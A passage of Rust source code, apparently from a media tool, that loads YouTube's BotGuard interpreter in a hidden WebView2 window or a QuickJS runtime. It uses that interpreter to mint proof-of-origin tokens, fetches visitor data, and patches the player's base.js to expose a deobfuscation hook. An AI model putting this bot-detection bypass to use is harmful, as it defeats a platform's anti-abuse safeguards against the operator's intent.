                        execute_native_fetch(&http_cl, bridge_port, req_json)
                    })
                    .map_err(|e| format!("QuickJS bind fetch failed: {e}"))?;
                    ctx.globals()
                        .set("__nada_native_fetch", fetch_fn)
                        .map_err(|e| format!("QuickJS set fetch failed: {e}"))?;
                    let random_fn = rquickjs::Function::new(ctx.clone(), |len: usize| -> rquickjs::Result<Vec<u8>> {
                        if len > 65536 {
                            return Err(rquickjs::Error::new_from_js_message(
                                "number",
                                "random byte length",
                                "requested random length exceeds 65536",
                            ));
                        }
                        let mut buf = vec![0u8; len];
                        if !buf.is_empty() {
                            getrandom::fill(&mut buf).map_err(|_| {
                                rquickjs::Error::new_from_js_message(
                                    "random",
                                    "bytes",
                                    "CSPRNG failure",
                                )
                            })?;
                        }
                        Ok(buf)
                    })
                    .map_err(|e| format!("QuickJS bind random failed: {e}"))?;
                    ctx.globals()
                        .set("__nada_random_bytes", random_fn)
                        .map_err(|e| format!("QuickJS set random failed: {e}"))?;
                    let mut opts = rquickjs::context::EvalOptions::default();
                    opts.strict = false;
                    ctx.eval_with_options::<(), _>(QUICKJS_POLYFILLS.as_bytes(), opts)
                        .map_err(|e| format!("QuickJS polyfill eval failed: {e}"))?;
                    Ok(())
                });

                if let Err(e) = poly_res {
                    let _ = init_tx.send(Err(e));
                    return;
                }
                let _ = init_tx.send(Ok(()));

                let arm_deadline = |timeout: Duration| {
                    let dl = qjs_epoch
                        .elapsed()
                        .saturating_add(timeout)
                        .as_millis()
                        .min(u64::MAX as u128)
                        .max(1) as u64;
                    js_deadline_ms.store(dl, Ordering::Release);
                };

                while let Ok(cmd) = rx.recv() {
                    match cmd {
                        QjsCmd::EvalAsync(script_body, timeout, reply) => {
                            let (req_id, cb_url, cb_rx) = bridge.register();
                            let wrapped = wrap_async_script(&script_body, &cb_url, bridge.token());
                            arm_deadline(timeout);
                            let eval_res: Result<(), String> = ctx.with(|ctx| {
                                let mut opts = rquickjs::context::EvalOptions::default();
                                opts.strict = false;
                                ctx.eval_with_options::<rquickjs::Value<'_>, _>(
                                    wrapped.as_bytes(),
                                    opts,
                                )
                                .map(|_| ())
                                .map_err(|e| format!("QuickJS async eval error: {e}"))
                            });
                            if let Err(e) = eval_res {
                                js_deadline_ms.store(0, Ordering::Release);
                                bridge.cancel(&req_id);
                                let _ = reply.send(Err(e));
                                continue;
                            }
                            let deadline = Instant::now() + timeout;
                            loop {
                                match rt.execute_pending_job() {
                                    Ok(true) => continue,
                                    Ok(false) => {}
                                    Err(_) => {}
                                }
                                let now = Instant::now();
                                if now >= deadline {
                                    if let Ok(raw) = cb_rx.try_recv() {
                                        let _ = reply.send(unwrap_callback_payload(&raw));
                                    } else {
                                        bridge.cancel(&req_id);
                                        let _ = reply.send(Err(
                                            "QuickJS async callback timed out".to_string(),
                                        ));
                                    }
                                    break;
                                }
                                let remaining = deadline.saturating_duration_since(now);
                                match cb_rx.recv_timeout(remaining.min(Duration::from_millis(50))) {
                                    Ok(raw) => {
                                        let _ = reply.send(unwrap_callback_payload(&raw));
                                        break;
                                    }
                                    Err(mpsc::RecvTimeoutError::Timeout) => {}
                                    Err(mpsc::RecvTimeoutError::Disconnected) => {
                                        bridge.cancel(&req_id);
                                        let _ = reply.send(Err(
                                            "QuickJS async callback channel disconnected"
                                                .to_string(),
                                        ));
                                        break;
                                    }
                                }
                            }
                            js_deadline_ms.store(0, Ordering::Release);
                        }
                        QjsCmd::EvalSync(expr, timeout, reply) => {
                            let wrapped = format!("JSON.stringify({expr})");
                            arm_deadline(timeout);
                            let res: Result<Value, String> = ctx.with(|ctx| {
                                let mut opts = rquickjs::context::EvalOptions::default();
                                opts.strict = false;
                                let s: String = ctx
                                    .eval_with_options(wrapped.as_bytes(), opts)
                                    .map_err(|e| format!("QuickJS sync eval error: {e}"))?;
                                parse_sync_json_result(&s)
                            });
                            while let Ok(true) = rt.execute_pending_job() {}
                            js_deadline_ms.store(0, Ordering::Release);
                            let _ = reply.send(res);
                        }
                    }
                }
            })
            .map_err(|e| format!("failed to spawn QuickJsHost thread: {e}"))?;

        init_rx
            .recv_timeout(Duration::from_secs(10))
            .map_err(|e| format!("QuickJsHost init timeout: {e}"))??;

        Ok(Self { tx })
    }
}

impl JsHost for QuickJsHost {
    fn eval_async_json(&self, script_body: &str, timeout: Duration) -> Result<Value, String> {
        let (reply_tx, reply_rx) = mpsc::channel();
        self.tx
            .send(QjsCmd::EvalAsync(script_body.to_string(), timeout, reply_tx))
            .map_err(|e| format!("QuickJsHost send failed: {e}"))?;
        reply_rx
            .recv_timeout(timeout + Duration::from_secs(2))
            .map_err(|e| format!("QuickJsHost async recv timeout: {e}"))?
    }

    fn eval_sync_json(&self, expr: &str, timeout: Duration) -> Result<Value, String> {
        let (reply_tx, reply_rx) = mpsc::channel();
        self.tx
            .send(QjsCmd::EvalSync(expr.to_string(), timeout, reply_tx))
            .map_err(|e| format!("QuickJsHost send failed: {e}"))?;
        reply_rx
            .recv_timeout(timeout + Duration::from_secs(2))
            .map_err(|e| format!("QuickJsHost sync recv timeout: {e}"))?
    }
}

#[cfg(windows)]
mod win_webview2 {
    use super::*;
    use raw_window_handle::{HasWindowHandle, RawWindowHandle, Win32WindowHandle, WindowHandle};
    use std::path::PathBuf;
    use windows_sys::Win32::System::Com::{CoInitializeEx, COINIT_APARTMENTTHREADED};
    use windows_sys::Win32::System::LibraryLoader::GetModuleHandleW;
    use windows_sys::Win32::UI::WindowsAndMessaging::{
        CreateWindowExW, DefWindowProcW, DestroyWindow, DispatchMessageW, GetMessageW,
        PeekMessageW, PostMessageW, RegisterClassW, TranslateMessage, MSG, PM_REMOVE, WM_APP,
        WNDCLASSW, WS_EX_NOACTIVATE, WS_EX_TOOLWINDOW, WS_POPUP,
    };

    const WM_NADA_CMD: u32 = WM_APP + 1;

    struct RawHwnd(isize);

    impl HasWindowHandle for RawHwnd {
        fn window_handle(&self) -> Result<WindowHandle<'_>, raw_window_handle::HandleError> {
            let nz = std::num::NonZeroIsize::new(self.0)
                .ok_or(raw_window_handle::HandleError::Unavailable)?;
            let handle = Win32WindowHandle::new(nz);
            Ok(unsafe { WindowHandle::borrow_raw(RawWindowHandle::Win32(handle)) })
        }
    }

    fn pump_messages() {
        let mut msg: MSG = unsafe { std::mem::zeroed() };
        while unsafe { PeekMessageW(&mut msg, std::ptr::null_mut(), 0, 0, PM_REMOVE) } != 0 {
            unsafe {
                TranslateMessage(&msg);
                DispatchMessageW(&msg);
            }
        }
    }

    fn wait_ready_pumping(
        webview: &wry::WebView,
        loaded: &AtomicBool,
        timeout: Duration,
    ) -> Result<(), String> {
        if loaded.load(Ordering::Acquire) {
            return Ok(());
        }
        let started = Instant::now();
        let deadline = started + timeout;
        let mut last_probe = Instant::now() - Duration::from_secs(5);
        while Instant::now() < deadline {
            pump_messages();
            if loaded.load(Ordering::Acquire) {
                return Ok(());
            }
            if started.elapsed() >= Duration::from_secs(2)
                && last_probe.elapsed() >= Duration::from_millis(600)
            {
                last_probe = Instant::now();
                let (tx, rx) = mpsc::channel();
                let cell = Arc::new(Mutex::new(Some(tx)));
                if webview
                    .evaluate_script_with_callback(
                        "JSON.stringify({ ready: document.readyState === 'complete', host: String(location.hostname || '') })",
                        move |res| {
                            if let Some(s) = cell.lock().unwrap().take() {
                                let _ = s.send(res);
                            }
                        },
                    )
                    .is_ok()
                {
                    let probe_deadline = Instant::now() + Duration::from_millis(300);
                    while Instant::now() < probe_deadline {
                        pump_messages();
                        if let Ok(raw) = rx.try_recv() {
                            if let Ok(val) = parse_sync_json_result(&raw) {
                                let ready =
                                    val.get("ready").and_then(Value::as_bool).unwrap_or(false);
                                let host =
                                    val.get("host").and_then(Value::as_str).unwrap_or("");
                                if ready && host.ends_with("youtube.com") {
                                    loaded.store(true, Ordering::Release);
                                    return Ok(());
                                }
                            }
                            break;
                        }
                        std::thread::sleep(Duration::from_millis(5));
                    }
                }
            }
            std::thread::sleep(Duration::from_millis(10));
        }
        Err("timed out waiting for hidden WebView2 page load".to_string())
    }

    pub struct WebView2JsHost {
        tx: Option<mpsc::Sender<QjsCmd>>,
        hwnd: isize,
    }

    impl Drop for WebView2JsHost {
        fn drop(&mut self) {
            drop(self.tx.take());
            if self.hwnd != 0 {
                unsafe {
                    PostMessageW(self.hwnd as *mut core::ffi::c_void, WM_NADA_CMD, 0, 0);
                }
            }
        }
    }

    impl WebView2JsHost {
        pub fn start(data_dir: PathBuf) -> Result<Self, String> {
            let (tx, rx) = mpsc::channel::<QjsCmd>();
            let (init_tx, init_rx) = mpsc::channel::<Result<isize, String>>();

            std::thread::Builder::new()
                .name("nada-webview2-host".to_string())
                .spawn(move || {
                    unsafe {
                        let _ = CoInitializeEx(std::ptr::null(), COINIT_APARTMENTTHREADED as u32);
                    }

                    let class_name: Vec<u16> = "NadaBgWebViewHost\0".encode_utf16().collect();
                    let hinstance = unsafe { GetModuleHandleW(std::ptr::null()) };
                    let wc = WNDCLASSW {
                        style: 0,
                        lpfnWndProc: Some(DefWindowProcW),
                        cbClsExtra: 0,
                        cbWndExtra: 0,
                        hInstance: hinstance,
                        hIcon: std::ptr::null_mut(),
                        hCursor: std::ptr::null_mut(),
                        hbrBackground: std::ptr::null_mut(),
                        lpszMenuName: std::ptr::null(),
                        lpszClassName: class_name.as_ptr(),
                    };
                    unsafe {
                        RegisterClassW(&wc);
                    }
                    let hwnd = unsafe {
                        CreateWindowExW(
                            WS_EX_TOOLWINDOW | WS_EX_NOACTIVATE,
                            class_name.as_ptr(),
                            class_name.as_ptr(),
                            WS_POPUP,
                            0,
                            0,
                            1,
                            1,
                            std::ptr::null_mut(),
                            std::ptr::null_mut(),
                            hinstance,
                            std::ptr::null(),
                        )
                    };
                    if hwnd.is_null() {
                        let _ = init_tx.send(Err("CreateWindowExW failed for WebView2 host".into()));
                        return;
                    }

                    let bridge = match CallbackBridge::start() {
                        Ok(b) => b,
                        Err(e) => {
                            unsafe { DestroyWindow(hwnd); }
                            let _ = init_tx.send(Err(e));
                            return;
                        }
                    };

                    let _ = std::fs::create_dir_all(&data_dir);
                    let mut web_ctx = wry::WebContext::new(Some(data_dir));
                    let loaded = Arc::new(AtomicBool::new(false));
                    let loaded_cb = Arc::clone(&loaded);

                    let raw_hwnd = RawHwnd(hwnd as isize);
                    let webview = match wry::WebViewBuilder::new_with_web_context(&mut web_ctx)
                        .with_url("https://www.youtube.com/robots.txt")
                        .with_visible(false)
                        .with_navigation_handler(|url| url == "https://www.youtube.com/robots.txt")
                        .with_new_window_req_handler(|_, _| wry::NewWindowResponse::Deny)
                        .with_on_page_load_handler(move |ev, url| {
                            if matches!(ev, wry::PageLoadEvent::Finished)
                                && url.contains("youtube.com")
                            {
                                loaded_cb.store(true, Ordering::Release);
                            }
                        })
                        .build(&raw_hwnd)
                    {
                        Ok(wv) => wv,
                        Err(e) => {
                            unsafe { DestroyWindow(hwnd); }
                            let _ = init_tx.send(Err(format!("WebView2 build failed: {e}")));
                            return;
                        }
                    };

                    let _ = init_tx.send(Ok(hwnd as isize));

                    loop {
                        pump_messages();
                        match rx.try_recv() {
                            Ok(QjsCmd::EvalAsync(script_body, timeout, reply)) => {
                                if let Err(e) =
                                    wait_ready_pumping(&webview, &loaded, Duration::from_secs(30))
                                {
                                    let _ = reply.send(Err(e));
                                    continue;
                                }
                                let (req_id, cb_url, cb_rx) = bridge.register();
                                let wrapped =
                                    wrap_async_script(&script_body, &cb_url, bridge.token());
                                if let Err(e) = webview.evaluate_script(&wrapped) {
                                    bridge.cancel(&req_id);
                                    let _ = reply.send(Err(format!("webview eval failed: {e}")));
                                    continue;
                                }
                                let deadline = Instant::now() + timeout;
                                loop {
                                    pump_messages();
                                    if let Ok(raw) = cb_rx.try_recv() {
                                        let _ = reply.send(unwrap_callback_payload(&raw));
                                        break;
                                    }
                                    if Instant::now() >= deadline {
                                        bridge.cancel(&req_id);
                                        let _ = reply.send(Err(
                                            "WebView2 async callback timed out".to_string(),
                                        ));
                                        break;
                                    }
                                    std::thread::sleep(Duration::from_millis(5));
                                }
                            }
                            Ok(QjsCmd::EvalSync(expr, timeout, reply)) => {
                                if let Err(e) =
                                    wait_ready_pumping(&webview, &loaded, Duration::from_secs(30))
                                {
                                    let _ = reply.send(Err(e));
                                    continue;
                                }
                                let (cb_tx, cb_rx) = mpsc::channel();
                                let cell = Arc::new(Mutex::new(Some(cb_tx)));
                                let wrapped = format!("JSON.stringify({expr})");
                                if let Err(e) = webview.evaluate_script_with_callback(
                                    &wrapped,
                                    move |res| {
                                        if let Some(s) = cell.lock().unwrap().take() {
                                            let _ = s.send(res);
                                        }
                                    },
                                ) {
                                    let _ = reply.send(Err(format!(
                                        "webview eval_with_callback failed: {e}"
                                    )));
                                    continue;
                                }
                                let deadline = Instant::now() + timeout;
                                loop {
                                    pump_messages();
                                    if let Ok(raw) = cb_rx.try_recv() {
                                        let _ = reply.send(parse_sync_json_result(&raw));
                                        break;
                                    }
                                    if Instant::now() >= deadline {
                                        let _ = reply.send(Err(
                                            "WebView2 sync callback timed out".to_string(),
                                        ));
                                        break;
                                    }
                                    std::thread::sleep(Duration::from_millis(5));
                                }
                            }
                            Err(mpsc::TryRecvError::Empty) => {
                                let mut msg: MSG = unsafe { std::mem::zeroed() };
                                let gm = unsafe {
                                    GetMessageW(&mut msg, std::ptr::null_mut(), 0, 0)
                                };
                                if gm <= 0 {
                                    break;
                                }
                                unsafe {
                                    TranslateMessage(&msg);
                                    DispatchMessageW(&msg);
                                }
                            }
                            Err(mpsc::TryRecvError::Disconnected) => break,
                        }
                    }

                    drop(webview);
                    unsafe {
                        DestroyWindow(hwnd);
                    }
                })
                .map_err(|e| format!("failed to spawn WebView2 host thread: {e}"))?;

            let hwnd = init_rx
                .recv_timeout(Duration::from_secs(15))
                .map_err(|e| format!("WebView2 host init timeout: {e}"))??;

            Ok(Self {
                tx: Some(tx),
                hwnd,
            })
        }
    }

    impl JsHost for WebView2JsHost {
        fn eval_async_json(&self, script_body: &str, timeout: Duration) -> Result<Value, String> {
            let (reply_tx, reply_rx) = mpsc::channel();
            let tx = self
                .tx
                .as_ref()
                .ok_or_else(|| "WebView2JsHost stopped".to_string())?;
            tx.send(QjsCmd::EvalAsync(script_body.to_string(), timeout, reply_tx))
                .map_err(|e| format!("WebView2JsHost send failed: {e}"))?;
            unsafe {
                PostMessageW(self.hwnd as *mut core::ffi::c_void, WM_NADA_CMD, 0, 0);
            }
            reply_rx
                .recv_timeout(timeout + Duration::from_secs(35))
                .map_err(|e| format!("WebView2JsHost async recv timeout: {e}"))?
        }

        fn eval_sync_json(&self, expr: &str, timeout: Duration) -> Result<Value, String> {
            let (reply_tx, reply_rx) = mpsc::channel();
            let tx = self
                .tx
                .as_ref()
                .ok_or_else(|| "WebView2JsHost stopped".to_string())?;
            tx.send(QjsCmd::EvalSync(expr.to_string(), timeout, reply_tx))
                .map_err(|e| format!("WebView2JsHost send failed: {e}"))?;
            unsafe {
                PostMessageW(self.hwnd as *mut core::ffi::c_void, WM_NADA_CMD, 0, 0);
            }
            reply_rx
                .recv_timeout(timeout + Duration::from_secs(35))
                .map_err(|e| format!("WebView2JsHost sync recv timeout: {e}"))?
        }
    }
}

pub fn start_default_js_host(
    storage_dir: Option<&std::path::Path>,
) -> Result<Arc<dyn JsHost>, String> {
    #[cfg(windows)]
    {
        let data_dir = storage_dir
            .map(|p| p.join("bg_webview"))
            .unwrap_or_else(|| std::env::temp_dir().join("nada-bg-webview"));
        if let Ok(wv) = win_webview2::WebView2JsHost::start(data_dir) {
            return Ok(Arc::new(wv));
        }
    }
    let _ = storage_dir;
    Ok(Arc::new(QuickJsHost::start()?))
}

#[derive(Clone, Debug)]
pub struct VideoContext {
    pub user_agent: String,
    pub visitor_data: String,
    pub content_pot: String,
    pub sts: u64,
}

#[derive(Clone)]
struct PlayerMeta {
    hash: String,
    sts: u64,
    fetched_at: Instant,
}

#[derive(Serialize, Deserialize)]
struct DiskPlayerCache {
    hash: String,
    sts: u64,
    patched_js: String,
}

fn is_valid_player_hash(hash: &str) -> bool {
    (4..=64).contains(&hash.len())
        && hash
            .bytes()
            .all(|b| b.is_ascii_alphanumeric() || b == b'_' || b == b'-')
}

fn load_disk_player_cache(storage_dir: &Path) -> Option<DiskPlayerCache> {
    let path = storage_dir.join("player_cache.json");
    let file = std::fs::File::open(&path).ok()?;
    if let Ok(meta) = file.metadata() {
        if meta.len() > MAX_PLAYER_CACHE_BYTES {
            return None;
        }
    }
    let mut raw = Vec::new();
    file.take(MAX_PLAYER_CACHE_BYTES + 1)
        .read_to_end(&mut raw)
        .ok()?;
    if (raw.len() as u64) > MAX_PLAYER_CACHE_BYTES {
        return None;
    }
    let parsed: DiskPlayerCache = serde_json::from_slice(&raw).ok()?;
    if !is_valid_player_hash(&parsed.hash) || parsed.sts == 0 || parsed.patched_js.is_empty() {
        return None;
    }
    Some(parsed)
}

fn save_disk_player_cache(storage_dir: &Path, cache: &DiskPlayerCache) {
    use std::io::Write;
    if !is_valid_player_hash(&cache.hash) || cache.sts == 0 || cache.patched_js.is_empty() {
        return;
    }
    if std::fs::create_dir_all(storage_dir).is_err() {
        return;
    }
    let Ok(bytes) = serde_json::to_vec(cache) else {
        return;
    };
    if (bytes.len() as u64) > MAX_PLAYER_CACHE_BYTES {
        return;
    }
    let tmp_path = storage_dir.join(format!("player_cache.json.tmp.{}", std::process::id()));
    let target_path = storage_dir.join("player_cache.json");
    let wrote = (|| -> std::io::Result<()> {
        let mut f = std::fs::OpenOptions::new()
            .create(true)
            .write(true)
            .truncate(true)
            .open(&tmp_path)?;
        f.write_all(&bytes)?;
        f.flush()?;
        Ok(())
    })();
    if wrote.is_ok() {
        if std::fs::rename(&tmp_path, &target_path).is_err() {
            let _ = std::fs::remove_file(&tmp_path);
        }
    } else {
        let _ = std::fs::remove_file(&tmp_path);
    }
}

struct BgState {
    user_agent: Option<String>,
    visitor_data: Option<(String, Instant)>,
    bg_valid_until: Option<Instant>,
    player: Option<PlayerMeta>,
}

pub struct BgEngine {
    host: Arc<dyn JsHost>,
    http: reqwest::Client,
    storage_dir: Option<PathBuf>,
    state: tokio::sync::Mutex<BgState>,
}

pub(crate) fn is_transient_transport_err(err: &reqwest::Error) -> bool {
    err.is_connect() || err.is_request() || err.is_timeout()
}

pub(crate) async fn send_with_transient_retry<F>(
    mut make_req: F,
) -> Result<reqwest::Response, reqwest::Error>
where
    F: FnMut() -> reqwest::RequestBuilder,
{
    let mut attempt = 0u64;
    loop {
        match make_req().send().await {
            Ok(resp) => return Ok(resp),
            Err(err) if attempt < 2 && is_transient_transport_err(&err) => {
                attempt += 1;
                tokio::time::sleep(Duration::from_millis(150 * attempt)).await;
            }
            Err(err) => return Err(err),
        }
    }
}

impl BgEngine {
    pub fn new(host: Arc<dyn JsHost>) -> Result<Self, String> {
        Self::with_storage_dir(host, None)
    }

    pub fn with_storage_dir(
        host: Arc<dyn JsHost>,
        storage_dir: Option<PathBuf>,
    ) -> Result<Self, String> {
        let http = reqwest::Client::builder()
            .connect_timeout(Duration::from_secs(10))
            .read_timeout(Duration::from_secs(20))
            .redirect(reqwest::redirect::Policy::limited(5))
            .build()
            .map_err(|e| e.to_string())?;
        Ok(Self {
            host,
            http,
            storage_dir,
            state: tokio::sync::Mutex::new(BgState {
                user_agent: None,
                visitor_data: None,
                bg_valid_until: None,
                player: None,
            }),
        })
    }

    pub fn http_client(&self) -> &reqwest::Client {
        &self.http
    }

    async fn eval_async(&self, script: &str, timeout: Duration) -> Result<Value, String> {
        let host = Arc::clone(&self.host);
        let script = script.to_string();
        tokio::task::spawn_blocking(move || host.eval_async_json(&script, timeout))
            .await
            .map_err(|e| format!("spawn_blocking join error: {e}"))?
    }

    async fn eval_sync(&self, expr: &str, timeout: Duration) -> Result<Value, String> {
        let host = Arc::clone(&self.host);
        let expr = expr.to_string();
        tokio::task::spawn_blocking(move || host.eval_sync_json(&expr, timeout))
            .await
            .map_err(|e| format!("spawn_blocking join error: {e}"))?
    }

    async fn ensure_botguard_locked(&self, st: &mut BgState, force: bool) -> Result<(), String> {
        let valid = !force
            && st
                .bg_valid_until
                .is_some_and(|until| Instant::now() < until);
        if valid && st.user_agent.is_some() {
            return Ok(());
        }

        const BOTGUARD_INIT_JS_TEMPLATE: &str = r#"
const hdrs = {
  "content-type": "application/json+protobuf",
  "x-goog-api-key": __NADA_JNN_KEY__,
  "x-user-agent": "grpc-web-javascript/0.1"
};
const cResp = await fetch("https://www.youtube.com/api/jnn/v1/Create", {
  method: "POST",
  headers: hdrs,
  body: JSON.stringify(["O43z0dpjhgX20SCx4KAo"])
});
if (!cResp.ok) throw new Error("BotGuard Create HTTP " + cResp.status);
const cJson = await cResp.json();
let cdata = cJson[0];
if (cJson.length > 1 && typeof cJson[1] === "string") {
  const raw = atob(cJson[1]);
  const bytes = new Uint8Array(raw.length);
  for (let i = 0; i < raw.length; i++) bytes[i] = (raw.charCodeAt(i) + 97) & 0xff;
  cdata = JSON.parse(new TextDecoder().decode(bytes));
}
let interp = (cdata[1] || []).find(Boolean);
if (!interp && cdata[2]) {
  let u = Array.isArray(cdata[2]) ? cdata[2].find(Boolean) : cdata[2];
  if (u && u.startsWith("//")) u = "https:" + u;
  if (u) {
    const parsed = new URL(u);
    const proto = String(parsed.protocol || "").toLowerCase();
    const host = String(parsed.hostname || "").toLowerCase();
    const rawHost = String(parsed.host || "");
    const allowedHost =
      host === "gstatic.com" || host.endsWith(".gstatic.com") ||
      host === "youtube.com" || host.endsWith(".youtube.com") ||
      host === "google.com" || host.endsWith(".google.com");
    if (
      proto !== "https:" ||
      rawHost.includes("@") ||
      rawHost.includes("\\") ||
      Boolean(parsed.username) ||
      Boolean(parsed.password) ||
      !allowedHost
    ) {
      throw new Error("Blocked untrusted BotGuard interpreter URL: " + u);
    }
    interp = await (await fetch(u)).text();
  }
}
if (!interp) throw new Error("BotGuard interpreter missing");
new Function(interp)();
const vmObj = globalThis[cdata[5]];
if (!vmObj || typeof vmObj.a !== "function") throw new Error("BotGuard VM global missing");
let vmFns = {};
await vmObj.a(cdata[4], (a, b, c, d) => { vmFns = { a, b, c, d }; }, true, undefined, () => {}, [[], []])[0];
const sigOut = [];
const bgResp = await new Promise(resolve => vmFns.a(resolve, [undefined, undefined, sigOut, undefined]));
const gResp = await fetch("https://www.youtube.com/api/jnn/v1/GenerateIT", {
  method: "POST",
  headers: hdrs,
  body: JSON.stringify(["O43z0dpjhgX20SCx4KAo", bgResp])
});
if (!gResp.ok) throw new Error("BotGuard GenerateIT HTTP " + gResp.status);
const gJson = await gResp.json();
if (gJson[0] && sigOut[0]) {
  const uw = s => Uint8Array.from(atob(s.replace(/[-_.]/g, c => ({ "-": "+", "_": "/", ".": "=" }[c]))), ch => ch.charCodeAt(0));
  window.__nada_minter = await sigOut[0](uw(gJson[0]));
  window.__nada_fallback_pot = null;
} else if (typeof gJson[3] === "string" && gJson[3].length > 0) {
  window.__nada_minter = null;
  window.__nada_fallback_pot = gJson[3];
} else {
  throw new Error("GenerateIT missing integrityToken/sigOut and fallback token: gJson=" + JSON.stringify(gJson).slice(0, 200));
}
return { ua: navigator.userAgent, ttl: Number(gJson[1] || 43200) };
"#;

        let api_key = resolve_jnn_api_key()?;
        let api_key_json = serde_json::to_string(&api_key)
            .map_err(|e| format!("failed to encode NADA_JNN_KEY: {e}"))?;
        let botguard_init_js = BOTGUARD_INIT_JS_TEMPLATE.replace("__NADA_JNN_KEY__", &api_key_json);

        let val = self
            .eval_async(&botguard_init_js, Duration::from_secs(20))
            .await?;
        let ua = val
            .get("ua")
            .and_then(Value::as_str)
            .filter(|s| !s.is_empty())
            .unwrap_or(BG_USER_AGENT_FALLBACK)
            .to_string();
        let ttl_secs = val
            .get("ttl")
            .and_then(Value::as_u64)
            .unwrap_or(43200)
            .saturating_sub(600)
            .max(60);
        st.user_agent = Some(ua);
        st.bg_valid_until = Some(Instant::now() + Duration::from_secs(ttl_secs));
        Ok(())
    }

    async fn fetch_visitor_data_if_needed(
        &self,
        ua: &str,
        cached: Option<(String, Instant)>,
    ) -> Result<(String, Instant), String> {
        if let Some((vd, fetched)) = cached {
            if fetched.elapsed() < VISITOR_TTL && !vd.is_empty() {
                return Ok((vd, fetched));
            }
        }
        let payload = serde_json::json!({
            "context": {
                "client": {
                    "clientName": "WEB",
                    "clientVersion": "2.20261123.08.00",
                    "hl": "en",
                    "gl": "ID"
                }
            }
        });
        let resp = send_with_transient_retry(|| {
            self.http
                .post("https://www.youtube.com/youtubei/v1/visitor_id?prettyPrint=false")
                .header(reqwest::header::USER_AGENT, ua)
                .header(reqwest::header::ORIGIN, "https://www.youtube.com")
                .header(reqwest::header::REFERER, "https://www.youtube.com/")
                .json(&payload)
        })
        .await
        .map_err(|e| format!("visitor_id request failed: {e}"))?;
        if !resp.status().is_success() {
            return Err(format!("visitor_id HTTP {}", resp.status()));
        }
        let json: Value = resp
            .json()
            .await
            .map_err(|e| format!("visitor_id json parse failed: {e}"))?;
        let vd = json
            .pointer("/responseContext/visitorData")
            .and_then(Value::as_str)
            .filter(|s| !s.is_empty())
            .ok_or_else(|| "visitor_id response missing visitorData".to_string())?
            .to_string();
        Ok((vd, Instant::now()))
    }

    async fn install_patched_player(&self, patched: &str) -> Result<bool, String> {
        let patched_json =
            serde_json::to_string(patched).map_err(|e| format!("base.js encode error: {e}"))?;
        let eval_script = format!(
            "(0, eval)({patched_json}); return {{ ready: Boolean(window._yt_player && typeof window._yt_player.__nada_deobf === 'function') }};"
        );
        let res = self
            .eval_async(&eval_script, Duration::from_secs(20))
            .await?;
        Ok(res.get("ready").and_then(Value::as_bool).unwrap_or(false))
    }

    async fn fetch_player_if_needed(
        &self,
        ua: &str,
        cached: Option<PlayerMeta>,
    ) -> Result<PlayerMeta, String> {
        if let Some(meta) = &cached {
            if meta.fetched_at.elapsed() < PLAYER_TTL {
                return Ok(meta.clone());
            }
        }
        let iframe_resp = send_with_transient_retry(|| {
            self.http
                .get("https://www.youtube.com/iframe_api")
                .header(reqwest::header::USER_AGENT, ua)
        })
        .await
        .map_err(|e| format!("iframe_api fetch failed: {e}"))?;
        if !iframe_resp.status().is_success() {
            return Err(format!("iframe_api HTTP {}", iframe_resp.status()));
        }
        let iframe_js = iframe_resp
            .text()
            .await
            .map_err(|e| format!("iframe_api body failed: {e}"))?;
        let hash = extract_player_hash(&iframe_js)
            .ok_or_else(|| "failed to parse player hash from iframe_api".to_string())?;

        if let Some(meta) = cached {
            if meta.hash == hash {
                return Ok(PlayerMeta {
                    hash,
                    sts: meta.sts,
                    fetched_at: Instant::now(),
                });
            }
        }

        if let Some(dir) = self.storage_dir.as_deref() {
            if let Some(disk_cache) = load_disk_player_cache(dir) {
                if disk_cache.hash == hash
                    && self
                        .install_patched_player(&disk_cache.patched_js)
                        .await
                        .unwrap_or(false)
                {
                    return Ok(PlayerMeta {
                        hash,
                        sts: disk_cache.sts,
                        fetched_at: Instant::now(),
                    });
                }
            }
        }

        let base_url = format!(
            "https://www.youtube.com/s/player/{}/player_ias.vflset/en_US/base.js",
            hash
        );
        let base_resp = send_with_transient_retry(|| {
            self.http
                .get(&base_url)
                .header(reqwest::header::USER_AGENT, ua)
        })
        .await
        .map_err(|e| format!("base.js fetch failed: {e}"))?;
        if !base_resp.status().is_success() {
            return Err(format!("base.js HTTP {}", base_resp.status()));
        }
        let base_js = base_resp
            .text()
            .await
            .map_err(|e| format!("base.js body failed: {e}"))?;

        let (patched, sts) = patch_base_js(&base_js)?;
        if !self.install_patched_player(&patched).await? {
            return Err("base.js evaluated but __nada_deobf was not installed".to_string());
        }
        if let Some(dir) = self.storage_dir.as_deref() {
            save_disk_player_cache(
                dir,
                &DiskPlayerCache {
                    hash: hash.clone(),
                    sts,
                    patched_js: patched,
                },
            );
        }
        Ok(PlayerMeta {
            hash,
            sts,
            fetched_at: Instant::now(),
        })
    }

    async fn mint_pot_locked(&self, ident: &str) -> Result<String, String> {
        let ident_json =
            serde_json::to_string(ident).map_err(|e| format!("ident encode error: {e}"))?;
        let script = format!(
            r#"
if (typeof window.__nada_minter === "function") {{
  const bytes = await window.__nada_minter(new TextEncoder().encode({ident_json}));
  let s = "";
  for (let i = 0; i < bytes.length; i++) s += String.fromCharCode(bytes[i]);
  const pot = btoa(s).replace(/\+/g, "-").replace(/\//g, "_");
  return {{ pot }};
}}
if (typeof window.__nada_fallback_pot === "string" && window.__nada_fallback_pot.length > 0) {{
  return {{ pot: window.__nada_fallback_pot }};
}}
throw new Error("missing __nada_minter and __nada_fallback_pot");
"#
        );
        let val = self.eval_async(&script, Duration::from_secs(10)).await?;
        val.get("pot")
            .and_then(Value::as_str)
            .filter(|s| !s.is_empty())
            .map(|s| s.to_string())
            .ok_or_else(|| "mint_pot returned empty pot".to_string())
    }

    pub async fn ensure_initialized(&self) -> Result<(), String> {
        let mut st = self.state.lock().await;
        self.ensure_botguard_locked(&mut st, false).await?;
        let ua = st
            .user_agent
            .as_deref()
            .unwrap_or(BG_USER_AGENT_FALLBACK)
            .to_string();
        let (vd, player) = tokio::try_join!(
            self.fetch_visitor_data_if_needed(&ua, st.visitor_data.clone()),
            self.fetch_player_if_needed(&ua, st.player.clone()),
        )?;
        st.visitor_data = Some(vd);
        st.player = Some(player);
        Ok(())
    }

    async fn fetch_external_pot(&self, video_id: &str) -> Option<String> {
        let base_url = match std::env::var("NADA_POT_PROVIDER_URL") {
            Ok(v) if v.trim().is_empty() => return None,
            Ok(v) => v.trim().trim_end_matches('/').to_string(),
            Err(_) => {
                if cfg!(windows) {
                    return None;
                }
                "http://127.0.0.1:4416".to_string()
            }
        };
        let url = format!("{base_url}/get_pot");
        let resp = self
            .http
            .post(&url)
